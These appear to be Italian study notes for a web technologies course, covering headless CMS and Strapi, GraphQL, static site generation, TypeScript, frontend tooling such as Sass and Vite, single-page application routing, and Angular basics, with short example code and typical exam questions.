- **Headless CMS** → CMS senza «testa»: separa CMA (corpo, organizzazione) dalla CDA (testa, presentazione); non gestisce la presentazione, espone solo un'API → contenuti distribuibili su qualsiasi canale.
- **Decoupled CMS** → CMS tradizionale con CMA e CDA disaccoppiate: si può usare la CDA inclusa o distribuire in altro modo via API della CMA; la maggior parte dei CMS tradizionali è oggi decoupled (es. WordPress).
- Domanda tipica: «Differenza tra headless e decoupled?» — Headless elimina del tutto la CDA (solo API); decoupled la mantiene ma la disaccoppia dalla CMA rendendo la distribuzione sostituibile.

### Sicurezza e diffusi [COPERTURA]
- Stesso CMS su molti siti → una vulnerabilità colpisce molti siti; aggiornare sempre (es. SQL injection WordPress 3.7.3–5.8.3, Joomla! 3.0.0–3.10.6 e 4.0.0–4.1.0).
- Diffusi: **WordPress** (~43% di tutti i siti web), Joomla, WooCommerce (e-commerce), MediaWiki (Wikipedia, Fandom, WikiHow). Installazione: dati connessione DB relazionale → tabelle → credenziali admin; poi contenuti, utenti, template.
- Headless diffusi: Strapi (Node.js), Wagtail (Django), Ghost (Node.js), CrafterCMS (Java).

### Strapi [COPERTURA]
- Progetto: `npx create-strapi-app@latest project-name`, `cd`, `npm run develop` → pannello admin su `/admin`, server sulla root. Risorse (content type, campi, relazioni, contenuti) definite via GUI.
- REST auto-generata: `GET/POST /api/:pluralApiId`, `GET/PUT/DELETE /api/:pluralApiId/:resourceId`.
- Token: Settings >` API Tokens (nome, durata, permessi lettura/scrittura per risorsa); header `Authorization: Bearer `< token>`, salvo endpoint pubblico.
```bash
npx create-strapi-app@latest project-name
cd project-name
npm run develop
```

```text
GET http://localhost:1337/api/professors
Authorization: Bearer `< token>
```
- Query: `populate` (risorse collegate), `fields` (campi e ordine), `filters`, `sort`, `pagination`. Filtri: `filters[field][operator]=value`, es. `[$eq]`, `[$gte]`, `[$contains]`, `[$containsi]` (case-insensitive).

### GraphQL
- Limiti di REST: **over-fetching** (si scaricano campi non usati), **under-fetching** (risorse collegate richiede richieste aggiuntive: utente → post → commenti…), evoluzione/versionamento. → Performance e trasferimenti deteriorati.
- **GraphQL** → linguaggio di query per API, di Facebook (open source 2015, `spec.graphql.org`): invece di endpoint predefiniti, il client dichiara **dichiarativamente** in query di quali dati ha bisogno; il server risponde con esattamente quei dati.
- Una query può chiedere campi di risorse collegate (cognome professori + titoli corsi) senza richieste extra; filtri analoghi a SQL (`credits >= 6 AND (title CONTAINS «Web» OR ...)` con `gte`, `or`, `containsi`). In Strapi il plugin GraphQL aggiunge Playground su `/graph`.
```mermaid
flowchart LR
  c[Client] -- query -->` g[GraphQL server]
  g -- dati -->` d[(Database)]
  g -- risposta -->` c
```

```text
query {
  professors {
    data { attributes { lastName } }
  }
}
```

```text
query {
  courses(filters: {
    credits: { gte: 6 },
    or: [{title: {containsi: "Web"}},
         {title: {containsi: "TypeScript"}}]
  }) { data { attributes { title, credits } } }
}
```
- Domanda tipica: «Che problemi risolve GraphQL rispetto a REST?» — Over-fetching e under-fetching: il client dichiara i campi esatti in una sola query, anche di risorse collegate, eliminando richieste molteplici e dati superflui.

### Generazione statica di siti
- Quando il CMS è inefficiente: dati che cambiano poco (es. menu ristorante mensile) → ogni caricamento paga una query al DB per lo stesso contenuto; caching aiuta ma resta overhead di calcolo + aggiornamento CMS.
- **Automatic static website generation** → pagine renderizzate una sola volta al cambiamento dei dati, agli utenti servite pagine statiche, molto più efficienti del rendering dinamico.
- Generatori: Hugo (Go), Gatsby (React), Jekyll (Ruby), Pelican (Python), Zola (Rust). Flusso: contenuti + templates → generatore → sito statico → web server → browser.
```mermaid
flowchart LR
  c[(Contenuti)] -->` g[Generatore statico]
  t[Templates] -->` g
  g -->` s[Sito statico] -->` w[Web server] -->` b[Browsers]
```
- Domanda tipica: «Quando conviene un generatore di siti statici?» — Quando i dati cambiano raramente: si renderizza una volta e si servono pagine statiche, evitando query/overhead per ogni richiesta.

## Lezione 22 — Esercitazione 1° Intercorso

### Contenuto [COPERTURA]
- Stub: solo «Esercizi FacSimile» — nessun concetto d'esame da questa lezione.

## Lezione 23 — TypeScript

### JavaScript e i tipi [COPERTURA]
- JS **dinamicamente tipizzato**: una variabile assume tipi diversi nel tempo (`x` → number → string). **Debolmente tipizzato**: cast impliciti (`"100" - 1 + "42"` → `9942: string`). Pratico per piccole attività web ma:
```js
let x;
console.log(typeof(x)); // undefined
x = 1.25e7;
console.log(typeof(x)); // number
x = "Hello Web Technologies!";
console.log(typeof(x)); // string
```

```js
let y = "100" - 1 + "42";
// string - number → number, number + string → string
console.log(`${y}: ${typeof(y)}`); // 9942: string
```
- Complessità alta → bug subdoli, DX peggiore (IDE poco aiutante), codice poco manutenibile. Bug solo a runtime: invocare non-funzione, proprietà sbagliata (`employee.nome`), metodo inesistente (`team.add`).

### Transpiler e TypeScript
- JS già onnipresente → niente nuovo linguaggio: nascono linguaggi che **compilano verso JS standard** (CoffeeScript, TS, Dart, Elm).
- **TypeScript** → nato 2012, Microsoft (core dev Anders Hejlsberg), **superset di JavaScript** con typing statico, compila a JS; flavor di JS più popolare.
```mermaid
flowchart LR
  s["Codice sorgente (nuovo linguaggio)"] -->` t[Transpiler]
  t -->` js["JavaScript standard"]
```
- Domanda tipica: «TypeScript è un nuovo linguaggio?» — No: è un superset di JavaScript; ogni codice JS valido è TS valido; `tsc` transpila in JS standard eseguibile ovunque giri JS.

### Installazione, compilazione, downleveling [COPERTURA]
- `npm install -g typescript` → `tsc` globale (o via `npx` da `node_modules`); file `.ts`. Il compilatore rileva bug anche in JS puro (es. TS2554 argomenti mancanti) e transpila `.ts` → `.js`.
- **Downleveling**: riscrive JS recente in vecchio (default target ES3: template string → `.concat()`); `tsc --target es6` per ES6. Vantaggio: feature moderne su browser vecchi.

### Dichiarare i tipi [COPERTURA]
- Primitivi `string`, `number`, `boolean`; assegnazione errata → TS2322. Array: `type[]` (`string[]`; push di elemento sbagliato = errore TS). Tipi di funzioni: input e output (`greet(name: string): string`; tipo sbagliato → TS2345).
```ts
let courseName: string = "Web Technologies";
let credits: number = 6;
let isGreat: boolean = true;
```

```ts
let langs: string[] = ["TypeScript", "JavaScript", "PHP"];
langs.push({name: "C#"}); // errore in TS, ok in plain JS
```

```ts
function greet(name: string): string {
  return `Hello ${name.toUpperCase()}`;
}
```
- Inferenza: senza annotazione TS inferisce dal contesto (`[1,2,3]` → `number[]`); inferire `any` moderno = errore (salvo `--strict false`).
- **Implicit any**: senza tipo e senza inferenza, vecchie versioni assumevano `any`; `noImplicitAny` → errore TS7006.

### Object type, proprietà opzionali [COPERTURA]
- **Object type**: si elencano proprietà e tipi (`{name: string, credits: number}`); proprietà mancante → TS2453, proprietà sconosciuta in literal → TS2353.
- Proprietà opzionali: `?` dopo il nome; l'oggetto può ometterla ma il valore è `undefined` → va gestito.
```ts
function printCourse(course: {name: string, credits: number}) {
  console.log(`Course name: ${course.name}`);
}
```

### Tipo `any`
- **`any`** → tipo speciale: con valore `any` si può fare qualsiasi cosa senza lamentela del compilatore; si rinuncia a ogni verifica (errori possibili a runtime, es. `x.foo()` su valore senza metodo). `typeof` di un `any` restituisce il tipo reale a runtime.
- Domanda tipica: «Che cosa succede con un valore di tipo any?» — Il compilatore non verifica nulla: operazioni sempre ammesse, errori rinviati a runtime; `any` disattiva il checking su quel valore.

### Union types e narrowing
- **Union type**: tipi combinati con `|` (`number | string`); operazioni valide solo se valide per ogni tipo dell'unione (`toUpperCase` su `number|string` → TS2339).
- Serve **narrowing**: `typeof code === "string"`, `Array.isArray(x)` → TS restringe il tipo per branch.
```ts
function printError(code: number | string) {
  console.log(`Error code: ${code}`);
}
printError(404);
printError("401 Unauthorized");
```

```ts
function printError(code: number | string) {
  if (typeof code === "string") {
    // in questo branch code è string
  } else {
    // in questo branch code è number
  }
}
```
- Domanda tipica: «Perché usare toUpperCase su una union number|string non compila?» — L'operazione deve valere per ogni membro dell'unione e `number` non ha `toUpperCase`; serve narrowing con `typeof` per restringere al branch `string`.

### Type alias e interfacce
- **Type alias**: nome a un tipo con `type` (DRY): `type Credits = number | string`.
- **Interface**: altro modo di nominare object type (`interface Course { name: string; credits: number }`).
```ts
type Credits = number | string;
type Course = {
  name: string,
  credits: Credits
}
```

```ts
interface Course {
  name: string;
  credits: number;
}
```
- Distinzione chiave: i **type non si riaprono** (ridefinizione → TS2300 duplicate identifier), le **interfacce si estendono sempre** (dichiarazioni omonime si fondono).
- Domanda tipica: «Type alias e interface: differenza?» — Entambi nominano tipi; solo le interface sono riapribili/estendibili (declaration merging), i type ridefiniti danno TS2300.

### Typing strutturale
- TS è **structuralmente tipizzato**: compatibilità solo da struttura/capacità dei tipi, non dai nomi (Java è nominativo). → `Pet` con stesse proprietà di `Person` passabile dove serve `Person`.
- Domanda tipica: «TS è nominalmente o strutturale?» — Strutturale: conta la forma, non il nome; oggetti con le stesse proprietà sono assegnabili anche se i tipi hanno nomi diversi.

### Estensioni e combinazioni [COPERTURA]
- `extends` tra interfacce: proprietà base richieste anche nel derivato (`Bird extends Pet` richiede `name` + `flies`).
- **Intersection types**: `&` combina tipi, il risultato ha proprietà di ciascuno (`type Bird = Pet & { flies: boolean }`).
```ts
type Bird = Pet & { flies: boolean }
```

### Type assertions, literal types, enum [COPERTURA]
- **Assertion** `as`: lo sviluppatore sa più di TS (es. `getElementById("name") as HTMLInputElement`); non enforce a runtime, solo compile-time.
- **Literal types**: tipi che sono valori specifici (`let alignment: "center"`); utili in union: `type Alignment = "center"|"left"|"right"` (valore fuori → TS2820).
- **Enum**: insieme di costanti nominate; valori numerati da 0 (`Priority.Medium` = 1).
```ts
const nameInput =
  document.getElementById("name") as HTMLInputElement;
```

```ts
type Alignment = "center" | "left" | "right";
alignment = "left";  // ok
alignment = "centre"; // errore TS2820
```

```ts
enum Priority {
  Low,
  Medium,
  High
}
```

### Function types
- Tipi di funzione con **function type expression**: `type stringDecoratorFunction = (x: string, mode: boolean) =>` string`; es. `() =>` string`.
```ts
type stringDecoratorFunction =
  (x: string, mode: boolean) =>` string;
```
- Domanda tipica: «Una funzione riassegnata con firma incompatibile compila?» — No: TS verifica la compatibilità delle firme; assegnare una funzione la cui firma non è compatibile con il tipo dichiarato produce errore di compilazione.

### Generics [COPERTURA]
- Motivazione: software riutilizzabile su dati attuali e futuri. Identity function con `any` perde il tipo al ritorno; con tipo fisso funziona solo per quello.
- **Type variables**: tipi che lavorano su tipi, tra `<` `>` dopo il nome: `identity<Type>(x: Type): Type`; tipo esplicito `identity<string>("Hello")` o inferito; l'informazione sul tipo è preservata (≠ `any`).
- Più type variables (`merge<T1, T2>`), array type-parametrici (`getFirst<T>(arr: T[]): T`), classi generiche (`CustomCollection<T>`).
```ts
function identity<Type>(x: Type): Type {
  return x;
}
let s = identity<string>("Hello"); // Type impostato esplicitamente
let n = identity(42);              // inferenza automatica
```

```ts
function merge<T1, T2>(x: T1, y: T2)
  : {field: T2, otherField: T1} {
  return {field: y, otherField: x};
}
```

```ts
class CustomCollection<T>` {
  list: T[] = [];
  addElement(element: T): number {
    return this.list.push(element);
  }
}
let c = new CustomCollection<string>();
```
- **Vincoli**: `T extends Animal` limita ai sottotipi di Animal e permette l'accesso alle loro proprietà (es. `species`).

### void, unknown, never
- **`void`**: ritorno di funzioni senza valore (senza `return` o con `return` vuoto).
- **`unknown`**: qualunque valore; come `any` ma più sicuro: nessuna operazione ammessa (TS18046) finché non si restringe o si fa cast.
- **`never`**: valori mai osservati: ramo irraggiungibile dopo aver discriminato tutti i casi di una union; ritorno di funzioni che lanciano sempre.
- Domanda tipica: «Differenza tra any e unknown?» — both ammettono qualsiasi assegnazione, ma con `unknown` il compilatore vieta operazioni finché il tipo non è ristretto/castato; `any` le permette tutte.

### Strictness [COPERTURA]
- Default opt-in (tipi opzionali, `any` quando non inferibile). **`noImplicitAny`**: errore su ogni implicit any. **`strictNullChecks`**: di default `null`/`undefined` assegnabili a qualunque tipo (la *billion dollar mistake*); il flag impone gestione esplicita (es. risultato di `find` può essere `undefined`). Versioni moderne: strict mode di default.

## Lezione 24 — Orientamento

### Contenuto [COPERTURA]
- Stub: «Orientamento magistrale e percorso lavorativo» — nessun concetto d'esame da questa lezione.

## Lezione 25 — Frontend Tooling

- **Frontend tooling** → insieme di strumenti che supportano gli sviluppatori e automatizzano le fasi di elaborazione del codice frontend: pre/post-processing CSS, framework CSS, bundling, minificazione, server di sviluppo, build.
  - Contesto: frontend moderno = molto JS client-side, molte librerie/moduli, transpilazione e downleveling, file serviti ottimizzati.
  - Domanda tipica: "Che cos'è il frontend tooling e quali fasi automatizza?" Schema: (1) definizione: strumenti che automatizzano l'elaborazione del codice frontend; (2) fasi: pre-processing CSS (Sass), post-processing (PostCSS), bundling, tree shaking, minificazione, dev server con live reload, build di produzione; (3) motivazione: il codice moderno è troppo grande e complesso per essere scritto e servito direttamente; (4) esempio: Vite che copre dev server + build.
- **CSS pre-processor** → compilatore speciale che genera codice CSS da file in una sua sintassi propria, che estende il CSS base (variabili, ecc.) per fogli di stile più mantenibili. Diffusi: Sass, LESS, Stylus.
  - Domanda tipica: "Differenza tra pre- e post-processor CSS?" Schema: (1) pre-processor = compilatore da sintassi estesa a CSS (Sass: variabili, nesting, mixins, moduli); (2) post-processor = trasforma CSS già esistente (downleveling, autoprefixing); (3) motivazione: il pre-processor serve a scrivere meglio, il post-processor a rendere compatibile/ottimizzato; (4) esempio: Sass compila → PostCSS autoprefixa.
- **CSS post-processor** → elabora e trasforma automaticamente fogli di stile già esistenti; il più diffuso è PostCSS.
  - Usi: downleveling (es. `oklch()`→`rgb()` per browser vecchi), autoprefixing (`-webkit-`, `-o-`), ottimizzazioni (minificazione, rimozione parti inutilizzate), convenzioni e rilevamento errori.
- **Sass** → «CSS with superpowers», pre-processor più diffuso, dal 2006; gli altri offrono le stesse funzionalità con sintassi diversa. Installazione: `npm install -g sass` (binario `sass` nel path); compilazione: `sass `< input.scss>` [output.css]`.
  - Due sintassi: SCSS (`.scss`, superset del CSS, la più popolare) e Indented Syntax (`.sass`, basata su indentazione come Python, la originale).
  - Domanda tipica: "Quali funzionalità offre Sass rispetto al CSS?" Schema: (1) variabili, nesting, mixins con parametri, moduli (`@use`), liste e mappe, controllo di flusso (@if/@each/@for/@while); (2) due sintassi SCSS/Indented; (3) motivazione: riutilizzo e manutenibilità dei fogli di stile; (4) limite: nesting eccessivo produce CSS troppo specifico.
- **Variabili Sass** → riuso di valori in tutto il foglio; alla compilazione ogni occorrenza è sostituita dal valore (`$font-stack: Helvetica, sans-serif;`).


```css
$font-stack: Helvetica, sans-serif;
$primary-color: #333;
body {
  font: $font-stack;
  color: $primary-color;
}
```


- **Nesting** → regole annidate che rispecchiano la gerarchia HTML, più leggibili. ⚠ Troppo nesting = cattiva pratica → CSS troppo specifico.


```css
.elem {
  color: red;
  span { color: blue; }
}
```


- **Mixin** → gruppo di dichiarazioni CSS/Sass riutilizzabile, dichiarato con `@mixin nome` e incluso con `@include`; accetta parametri anche con valori predefiniti (`@mixin theme($color: DarkBlue)`).


```css
@mixin theme($color: DarkBlue) {
  background: $color;
  color: #fff;
}
```


- **Moduli e partials** → `@use 'nomefile'` importa un altro file accedendo ai membri (`base.$primary-color`); i file con nome che inizia per `_` sono partials: inclusi solo da altri file, Sass non genera per loro CSS autonomo.
- **Liste e mappe** → liste: sequenze di valori con separatore coerente (virgole/spazi/slash); mappe: coppie `<key>:<value>` con chiavi univoche.
- **Controllo di flusso Sass** → `@if`/`@else` (stili condizionali), `@each` (iterazione su lista/mappa, es. `@each $sizeName, $sizeMaxWidth in $sizes`), `@for`/`@while` (cicli usuali).


```css
@each $sizeName, $sizeMaxWidth in $sizes {
  .hidden-#{$sizeName} { display: none; }
}
```


- **CSS frameworks** → nascono perché si risolvono sempre gli stessi problemi: layout, tipografia coerente, stile tabelle/listi/componenti, reset degli stili user agent. Diffusi: Bootstrap (il più popolare, nato in Twitter), Tailwind (utility-first), Materialize, Foundation, Bulma, PureCSS.
  - Utilizzo: file CSS da importare; serviti da sé oppure via CDN (rapidi per prototyping, ma con implicazioni sulla privacy).
  - Personalizzazione: ricompilazione (molti framework sono in Sass: cambi variabili di build come colori/font/dimensioni) oppure override con stili custom.
  - Domanda tipica: "Come si personalizza un framework CSS?" Schema: (1) ricompilando il framework cambiando le variabili di build (colori, font, dimensioni) se è scritto in Sass; (2) in alternativa definendo stili custom che sovrascrivono quelli del framework (override); (3) motivazione: evitare che il sito assomigli a tutti gli altri costruiti con lo stesso framework; (4) limite: l'override può aumentare la specificità e il peso del CSS.
- **Bundling** → combina più file CSS o JS in un unico file, così il browser esegue meno richieste HTTP. Le richieste aggiuntive introducono latenza e il caching aiuta solo ai caricamenti successivi → il primo caricamento ne paga il costo.
  - ⚠ L'ordine di concatenazione dei file nel bundle conta.
  - Prima degli ES modules nei browser non c'era modo nativo di scrivere JS modulare; bundler come Webpack, Rollup e Parcel concatenano i moduli sorgente in forma comprensibile ai browser.
  - Domanda tipica: "Perché si usa il bundling?" Schema: (1) meno richieste HTTP → meno latenza, soprattutto al primo caricamento (il caching non aiuta lì); (2) unisce moduli in un unico file caricabile dal browser; (3) motivazione: le app moderne hanno centinaia di moduli; (4) limite: l'ordine dei file nel bundle è importante.
- **Tree shaking** → eliminazione del codice morto: il bundler analizza import ed export e pota dal bundle tutto il codice non usato. Impatto significativo sulla dimensione del bundle e sulle prestazioni di caricamento.
  - Motivazione: spesso di un modulo grande serve solo una funzione; includerlo intero è inefficiente.
  - Domanda tipica: "Cos'è il tree shaking e su cosa si basa?" Schema: (1) eliminazione del codice morto dal bundle finale; (2) si basa sull'analisi statica di import/export dei moduli; (3) motivazione: ridurre dimensione del bundle e tempo di caricamento; (4) limite: funziona bene con moduli ES (export statici), meno con codice dinamico.
- **Minificazione** → rimuove spazi superflui e accorcia il codice sorgente senza impattarne la funzionalità → file «minified». Gli umani hanno bisogno di indentazione e nomi espliciti, i browser no; l'effetto cresce con la dimensione del sorgente.
  - Dati: React 18.2.0 ≈ 85 kB → ≈ 25 kB (~70% di compressione); Moment.js 2.29.4 ≈ 151 kB → ≈ 75 kB (~50%).
  - Domanda tipica: "Cos'è la minificazione e quanto comprime?" Schema: (1) rimozione spazi superflui e accorciamento dei nomi senza cambiare funzionalità; (2) effetto maggiore su file grandi: React ~70%, Moment ~50%; (3) motivazione: i browser non hanno bisogno di codice leggibile; (4) limite: il codice minificato è illeggibile per umani → va tenuto l'originale per il debug.
- **Vite** (si pronuncia «veet») → strumento di sviluppo e deployment con due componenti: development server (funzionalità avanzate, live reload al cambio dei sorgenti) e build tool (asset statici altamente ottimizzati per la produzione).
  - Creazione: `npm create vite@latest` (chiede nome, framework, variante); script in `package.json`: `dev` (dev server con watch e reload automatico), `build` (`tsc && vite build`, bundle ottimizzato), `preview` (server statico che serve i file della build).
  - Sass: si installa `sass` nelle dev dependencies e si importa nel file principale (es. `main.ts`); Vite lo rileva, lo compila e lo mette in bundle dopo il CSS originale.
  - Fasi della build: analisi delle risorse realmente usate → compilazione (Sass→CSS, TS→JS) → bundling (CSS in un file, JS in un file) → minificazione → filename fingerprinting → distribuzione in `/dist` con `index.html` aggiornato.
  - Domanda tipica: "Cosa fa Vite in fase di build?" Schema: (1) analizza le risorse usate, compila Sass/TS, fa bundling e minificazione; (2) applica il filename fingerprinting e sposta tutto in `/dist` aggiornando `index.html`; (3) motivazione: asset piccoli, cache controllata, zero configurazione; (4) limite: è solo il lato build — il dev server è l'altra componente.


```json
{
  "scripts": {
    "dev": "vite",
    "build": "tsc && vite build",
    "preview": "vite preview"
  }
}
```


- **Filename fingerprinting** → i bundle hanno nomi tipo `index-v5kLGx6_.css` dove la parte finale è un hash del contenuto: il nome cambia a ogni build modificata. Evita la cache staleness (con `index.css` fisso, un browser che ha visitato la pagina poco prima userebbe ancora la vecchia versione in cache).
  - Domanda tipica: "A cosa serve il filename fingerprinting?" Schema: (1) nome del file = nome base + hash del contenuto; (2) ogni modifica al contenuto cambia il nome → il browser scarica subito la nuova versione; (3) motivazione: con nomi fissi la cache staleness servirebbe file vecchi dopo il rilascio; (4) limite: serve invalidare/aggiornare l'HTML che referenzia i nuovi nomi (Vite lo fa in `index.html`).

## Lezione 26 — Single Page Applications

- **Applicazione multi-pagina** → nell'approccio multi-pagina ogni navigazione verso una pagina diversa causa un full-reload della pagina web; le pagine sono generate sul server (CGI, PHP, Node.js/Express) e una volta raggiunte il browser sono intrinsecamente statiche.

  - Domanda tipica: "Cos'è un'applicazione multi-pagina e come genera le sue pagine?" Schema: (1) ogni navigazione verso una pagina diversa causa un full-reload della pagina web; (2) le pagine sono generate sul server (CGI, PHP, Node.js/Express); (3) una volta raggiunte, le pagine sono intrinsecamente statiche; (4) motivazione: è l'approccio che la SPA supera aggiornando dinamicamente il contenuto senza reload.
- **SPA (Single-Page Application)** → reagisce all'input dell'utente aggiornando dinamicamente il contenuto della pagina corrente invece di caricare una nuova pagina dal server; l'intera applicazione è caricata nella richiesta iniziale e la pagina non viene mai ricaricata.
  - La complessità del rendering si sposta dal server al client: da thin client a thick client; applicazioni JavaScript-intensive.
  - Navigando verso una vista diversa la pagina non si ricarica: i dati sono fetchati da un backend (es. REST) e il JS client crea dinamicamente la nuova vista.
  - Domanda tipica: "Definisci una SPA e differenziala da un'app multi-pagina." Schema: (1) SPA = un unico documento, tutto il codice caricato subito, aggiornamenti dinamicamente senza reload; (2) multi-pagina = ogni navigazione causa full-reload e nuova pagina dal server; (3) motivazione: in SPA l'interazione è più rapida e simile a un'app desktop, il server fa solo API; (4) limite: primo caricamento più pesante.
- **Client-side routing** → le viste di una SPA si chiamano views; navigazione e aggiornamenti sono gestiti interamente lato client senza ricaricare la pagina. Coinvolge: aggiornamento dell'URL, caricamento/rendering del contenuto, interazione con la History API per far funzionare back e forward.
  - Componenti chiave: Router (mappatura URL↔views), View rendering (meccanismo di rendering delle views), History management (History API per la cronologia).
  - Obiettivo: l'utente interagisce come con un'app multi-pagina, con back/forward funzionanti.
  - Domanda tipica: "Quali sono i componenti del client-side routing?" Schema: (1) Router = mappatura URL→view; (2) view rendering = come si rende la view; (3) history management = History API per cronologia/back-forward; (4) motivazione: senza History API i pulsanti back non funzionerebbero in una SPA.
- **SPA in JavaScript vanilla** → documento HTML unico con solo `<div id="app"></div>` vuoto + script `main.js`; lo script crea navbar, contenitore principale e footer: navbar e footer non cambiano tra le viste, il contenuto sì.


```html
<body>
  `< div id="app"></div>
  `< script type="module" src="./src/js/main.js"></script>
</body>
```


- **Definizione delle rotte** → oggetto indicizzato per path: `{ "/": { title: "Home", render: home }, "/about": {...} }`; ogni rotta ha title (titolo pagina) e funzione render che restituisce una stringa HTML (semplice; può diventare un template engine).


```js
const routes = {
  "/": { title: "Home", render: home },
  "/about": { title: "About", render: about },
};
```


- **Funzione router** → cerca la rotta di `location.pathname`; se esiste aggiorna `document.title` e `content.innerHTML = view.render()`. Se nessuna rotta corrisponde: `history.replaceState()` con stato vuoto e path `/` e richiama se stessa.


```js
function router() {
  let view = routes[location.pathname];
  if (view) {
    document.title = view.title;
    content.innerHTML = view.render();
  }
}
```


- **Gestione della navigazione** → i link interni alla SPA si marcano con l'attributo custom `data-link`; un listener su click fa `preventDefault()`, `history.pushState("", "", href)` e chiama `router()`. Il router è eseguito anche su `popstate` (pulsante back) e `DOMContentLoaded` (refresh della pagina).
  - Domanda tipica: "Come funziona il client-side routing in una SPA vanilla?" Schema: (1) rotte = mappa path→{title, render}; (2) click su link `[data-link]` → preventDefault + pushState + router(); (3) popstate e DOMContentLoaded rieseguono il router per back/forward e refresh; (4) motivazione: pushState aggiorna l'URL senza reload, popstate ripristina la vista corretta.


```js
window.addEventListener("click", e =>` {
  if (e.target.matches("[data-link]")) {
    e.preventDefault();
    history.pushState("", "", e.target.href);
    router();
}});
```


- **Componenti** → decomposizione della UI in componenti modulari: ogni componente incapsula una funzionalità, è unico responsabile del rendering della propria UI e del proprio stato interno. Tre caratteristiche: Modularità (self-contained), Incapsulamento (business logic, stato, layout, stili propri), Riusabilità (in più parti dell'app).
  - Da zero con i Custom Elements: classe che estende `HTMLElement` + `customElements.define("click-counter", Counter)` → uso `<click-counter>`; il componente gestisce il proprio stato e reagisce ai propri eventi.
  - Domanda tipica: "Perché si decompone la UI in componenti?" Schema: (1) le viste-monolite diventano difficultili da mantenere e riusare; (2) componente = unità self-contained con stato, logica, layout e stili propri; (3) benefici: modularità, incapsulamento, riusabilità; (4) esempio: `<click-counter>` come Custom Element.
- **Vantaggi delle SPA** → esperienza utente più dinamica (simile a desktop); caricamento iniziale più lento (scarica l'intera app) ma successivi molto più veloci. Carico del server ridotto: si fetcha solo il dato richiesto e solo quando serve, senza trasferire ripetutamente interi documenti HTML → meno carico e meno banda.
- **AJAX / XMLHttpRequest** → prima della Fetch API (ES6) le richieste di rete usavano AJAX (Asynchronous JavaScript And XML) via l'interfaccia `XMLHttpRequest`: crei l'oggetto, imposti la callback di completamento, inizializzi con metodo/URL/modalità, invii. Oggi sostituito dalla Fetch API ma ancora comune nei pacchetti.
  - Domanda tipica: "Cos'è AJAX e come si usa XMLHttpRequest?" Schema: (1) AJAX = richieste asincrone senza reload di pagina; (2) flusso: new XMLHttpRequest → callback onreadystatechange/onload → open(metodo, url) → send(); (3) oggi sostituito dalla Fetch API ma ancora presente nei pacchetti; (4) motivazione: permette di fetchare dati REST da una SPA.
- **Sfide delle SPA** (To-do List da zero in JS puro) → State management (tenere stato e UI aggiornati dopo ogni cambio), DOM manipulation (molto boilerplate con la document API), client-side routing (router elementare non basta: rotte parametriche, redirect), rendering efficiente (ridisegnare l'intera lista a ogni aggiornamento è inefficiente).
- **Frontend framework** → fornisce soluzioni pronte alle sfide delle SPA; include tipicamente tooling per generazione di codice boilerplate e automazione di build/deployment; offre un modo standardizzato di costruire frontend che facilita il passaggio tra progetti. Esempi: Angular, React, Vue.js, Ember, Svelte.
  - Domanda tipica: "Perché usare un frontend framework invece di JS puro?" Schema: (1) le sfide (stato, DOM, routing, rendering) sono già risolte dal framework; (2) tooling per boilerplate + build/deploy automatizzati; (3) standardizzazione → facilità di passaggio tra progetti dello stesso framework; (4) motivazione: a mano il codice cresce in boilerplate e difetti.

## Lezione 27 — Angular

- **Frontend framework (Angular)** → insieme predefinito di componenti software, strumenti e best practice che fa da fondazione per lo sviluppo di SPA. Angular: sviluppato da Google, v2.0 nel 2016, v22 (ultimo major) a giugno 2026; molto diffuso in Italia e nell'enterprise.
  - Caratteristiche: Batteries included (opinionato e completo: DI, routing inclusi → meno decision fatigue, coerenza tra progetti), Developer tooling, Migration support, Best practices (imposte dall'inizio + TypeScript imposto).
  - CLI: `npm install -g @angular/cli@22`; progetto nuovo: `ng new angular-app --style=scss --routing --ssr=false`; esecuzione: `ng serve` (genera bundle, watch mode, serve su `http://localhost:4200/`). IDE: VS Code + estensione Angular Language Service (opzionale ma raccomandata).
  - Domanda tipica: "Quali sono le caratteristiche distintive di Angular?" Schema: (1) batteries included: DI, routing, tooling inclusi → opinionato ma completo; (2) TypeScript imposto e best practice dall'inizio; (3) tooling forte (CLI, migration support); (4) motivazione: coerenza tra progetti enterprise e produttività.
- **Componente Angular** → i mattoni delle app: ogni componente definisce funzione e aspetto di un elemento attraverso stato, business logic ed eventi, layout HTML e stile CSS propri. Un componente può contenere altri componenti → l'app è un albero di componenti.
  - È una classe TypeScript, standalone di default, annotata con `@Component({ selector, template, styles })`; metadati che specificano layout HTML e stili.
  - `selector` → dove Angular rende il componente: un'istanza per ogni elemento HTML corrispondente (es. `<app-root>`).
  - Template/stili esterni: `templateUrl` e `styleUrl` al posto di `template`/`styles`, percorsi relativi alla classe TS.
  - Domanda tipica: "Cos'è un componente Angular e come si dichiara?" Schema: (1) classe TS con decoratore `@Component` e metadati selector/template/styles; (2) selector = selettore HTML che decide dove renderizzarlo; (3) component tree: i componenti contengono altri componenti; (4) motivazione: incapsulamento di stato, logica, layout e stili.


```ts
@Component({
  selector: 'app-root',
  template: "<h1>Hello, Angular!</h1>",
  styles: "h1 {color: #570082;}",
})
export class App {}
```


- **Interpolazione** → espressioni dentro `{{ }}` nei template sono valutate e il risultato, convertito in stringa, è reso nel template (es. `{{name.toUpperCase()}}`).


```ts
@Component({
  template: "<h1>Hello {{name.toUpperCase()}}!</h1>",
})
export class App {
  name = 'Web Technologies';
}
```


- **Signal** → avvolge un valore e notifica ad Angular quando cambia; Angular tiene traccia dei signal letti nei template (utile con OnPush, strategy di default in Angular 22). Si creano con `signal()`, si leggono chiamandoli come funzioni, si modificano con `set()` o `update()`.
  - `const counter = signal(0); counter(); counter.set(10); counter.update(n =>` n + 1);`
  - Domanda tipica: "Come si crea e si aggiorna un signal?" Schema: (1) `signal(valore iniziale)` crea un signal writeable; (2) lettura chiamandolo come funzione, scrittura con `set(nuovo)` o `update(fn);` (3) Angular traccia i signal letti nei template → reattività granulare; (4) caso limite: su un computed `set`/`update` danno errore.


```ts
const counter = signal(0);
counter(); // leggi il valore
counter.set(10); // imposta un nuovo valore
counter.update(n =>` n + 1); // aggiorna il valore
```


- **Composizione di componenti** → nuovi componenti con `ng generate component counter` (genera template HTML, test, classe TS, file di stili); per usarne uno dentro un altro si importa la classe e la si aggiunge a `imports` nei metadati, poi si usa il selector nel template (`<app-counter />`).

  - Domanda tipica: "Come si compone un componente dentro un altro in Angular?" Schema: (1) `ng generate component counter` genera template HTML, test, classe TS e file di stili; (2) si importa la classe del figlio e la si aggiunge a `imports` nei metadati del componente padre; (3) si usa il selector nel template (`<app-counter />`); (4) motivazione: l'app è un albero di componenti riusabili e incapsulati.
- **Gestione degli eventi** → sintassi tra parentesi tonde: `<button (click)="increment()">` dove `increment()` è un metodo del componente.
